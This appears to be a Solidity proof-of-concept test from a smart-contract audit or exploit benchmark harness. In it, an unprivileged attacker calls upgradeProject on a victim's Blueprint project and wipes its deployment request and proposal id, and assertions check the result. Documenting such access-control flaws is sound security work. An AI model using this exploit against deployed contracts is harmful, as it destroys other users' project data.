// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_421_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        bytes32 pid = keccak256("victim-project");

        // Victim creates a project with a deployment request.
        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");

        // Sanity: deployment request exists.
        (, , bytes32[] memory before) = blueprint.getProjectInfo(pid);
        assertEq(before.length, 1, "setup failed");

        // Attacker (unprivileged) nullifies the victim's deployment request.
        bytes memory data = abi.encodeCall(BlueprintCore.upgradeProject, (pid));
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Verify the deployment request id was wiped.
        (, bytes32 proposalId, bytes32[] memory afterList) = blueprint.getProjectInfo(pid);
        assertEq(proposalId, bytes32(0), "proposal not wiped");
        assertEq(afterList.length, 0, "deployment request not wiped");
    }
}
